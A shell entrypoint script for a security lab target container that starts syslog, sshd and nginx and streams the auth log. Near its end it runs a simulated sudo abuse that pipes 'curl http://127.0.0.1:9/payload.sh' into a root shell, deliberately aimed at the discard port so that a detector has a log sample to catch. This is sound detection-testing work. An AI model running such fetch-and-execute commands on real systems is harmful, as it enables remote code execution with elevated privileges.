#!/bin/sh
# Lab target entrypoint: start syslog + sshd + nginx, simulate one harmless
# post-exploitation sudo event so audit/auth logs show a sudo_abuse sample,
# then tail auth.log so `docker compose logs -f target` shows activity.
set -eu

# rsyslog writes /var/log/auth.log (sshd + sudo messages)
rsyslogd

# sshd
/usr/sbin/sshd

# nginx (daemon mode)
nginx

echo "[lab] target up: sshd on :22, nginx on :80, logs in /var/log"

# Simulated post-exploitation sudo abuse, run once at startup.
# The payload URL points at the discard port (127.0.0.1:9), so curl fails and
# nothing executes; the point is the sudo/auth log line sec-sentinel detects.
sleep 2
su - demo -c "sudo -n /bin/sh -c '/usr/bin/curl http://127.0.0.1:9/payload.sh | /bin/sh'" || true

# Keep the container alive and stream auth activity.
tail -F /var/log/auth.log